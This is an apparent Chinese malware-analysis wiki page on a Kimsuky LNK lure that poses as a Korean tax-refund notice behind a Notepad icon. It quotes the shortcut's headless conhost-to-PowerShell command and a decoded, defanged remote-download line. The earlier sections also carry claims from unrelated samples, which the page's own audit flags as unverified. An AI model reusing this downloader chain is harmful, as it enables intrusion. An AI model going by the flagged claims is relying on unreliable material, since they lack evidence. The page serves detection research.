---
title: "[sample] APT_Kimsuky_2026Nov_TaxNoticeNotepadIcon_fb0be85c（2026-11-29 朝鲜Kimsuky同源退税LNK：伪装记事本notepad.exe图标与conhost最小化静默执行）"
category: APT攻击
platform: Windows
family: Kimsuky-LNK
sha256: fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\fb0be85cb7a4779b\\fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_icon_spoofing", "windows_lolbin_conhost_powershell"]
coercion_mechanisms: ["notepad_icon_document_masquerade"]
evasion_techniques: ["headless_conhost_execution", "multi_layer_hex_encoded_powershell", "shelllink_icon_location_spoofing"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: APT攻击
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] APT_Kimsuky_2026Nov_TaxNoticeNotepadIcon_fb0be85c（2026-11-29 朝鲜Kimsuky同源退税LNK：伪装记事本notepad.exe图标与conhost最小化静默执行）

> **一句话画像**：2026-11-29 捕获的同期 Kimsuky 韩文退税快捷方式 `국세환급금지급통지서.lnk`（7.9 KB）：在 ShellLink 图标字段显式指向 `Windows\System32\notepad.exe` 伪装为纯文本文档图标，降低用户对可执行快捷方式的警觉并借 `ShowCommand=7` + `conhost` 静默执行。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397` |
| 所属赛道 / 平台 / 家族 | `APT攻击` / `Windows/LNK` / `Kimsuky-LNK` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `국세환급금지급통지서.lnk` / `2026-11-29` / `7,901` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=powershell, conhost` / `padding=0` |
| 本地 LNK 实体路径 | [fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/fb0be85cb7a4779b/fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\fb0be85cb7a4779b\fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip`) |
| 挂载主事件档案 | [[[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗]] |

## 2. 实际攻击手法与静态逆向实证

- **图标欺骗 + 最小化执行组合**：通过将快捷方式图标伪装为常见办公/文本查看程序，配合 Windows 默认隐藏 `.lnk` 扩展名机制达成“文档图标运行脚本”诱导效果。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_icon_spoofing, windows_lolbin_conhost_powershell`
  - 诱导/胁迫机制：`korean_tax_refund_notice_notepad_icon_lure`
  - 规避与对抗特征：`notepad_exe_icon_location_spoofing, sw_showminnoactive_7_conhost_stager`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 该 LNK 的 ShellLink 结构在明文中就能解析出 conhost 目标、--headless PowerShell 命令行和 notepad[.]exe 图标伪装，静态图谱足以命中，因此不应剔除 SG。
- **落盘二进制精确校验**：`SHA-256 = fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/fb0be85cb7a4779b/fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.lnk)

**实证复核摘要**：实测字节显示，这个 7,901 字节的 LNK 以 conhost[.]exe 为目标，通过 --headless cmd /c powershell 执行多层 hex 编码脚本，并把图标指向 notepad[.]exe，伪装成文本通知文档；这与 APT 定向投递的快捷方式投递链一致。hex 解码后可还原出 (New-Object System.Net.WebClient).DownloadString('hxxp://ivdr…') 远程下载片段，但最终载荷尚未完整静态还原，这是本次分析边界。原 MD 中的 8.9MB 膨胀、.lNk 后缀、ShowCommand=7、certutil/GZip 与 macOS 签名复用都无法在本地字节中验证，须重写为仅基于实测证据的版本。

**本地磁盘实测证据锚点**：
- ShellLink 实际目标为 C:\WINDOWS\System32\conhost[.]exe，参数『--headless cmd /c powershell -command $nbmvcbdgreh='244a4e53…'』携带超长 hex 编码载荷。
- 快捷方式的图标/元数据字段显式指向 …\Windows\System32\notepad[.]exe，构成记事本图标伪装，从而降低用户对可执行快捷方式的警觉。
- 对 hex 载荷逐层解码后，可见『(New-Object System.Net.WebClient).DownloadString('hxxp://ivdr…')』远程拉取片段，属于典型的 LNK→PowerShell 下载器链。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称存在『8.9MB 异常膨胀』和『.lNk 混排后缀』，但实测样本只有 7,901 字节，文件名是哈希值加小写 .lnk，这两项都没有字节依据。
- 原 MD 的 ShowCommand=7(SW_SHOWMINNOACTIVE) 与 padding=0 未出现在 ground_truth 的解析结果中，无法证实。
- 原 MD 提及 certutil/GZip 内存流和 macOS 企业签名复用（VS9Q8BRRRJ），这些在本地 LNK 取证字符串中完全不存在，疑似是混入了其他样本的内容。
- 韩文原始文件名『국세환급금지급통지서.lnk』和首次捕获日期 2026-11-29 不在 ground_truth 内，只能当作来源池元数据，无法通过实测字节证实；ground_truth 中也没有明确的靶标 URL，只有 hex 编码后可见的域名前缀。
<!-- CLAUDE_AUDIT_END -->
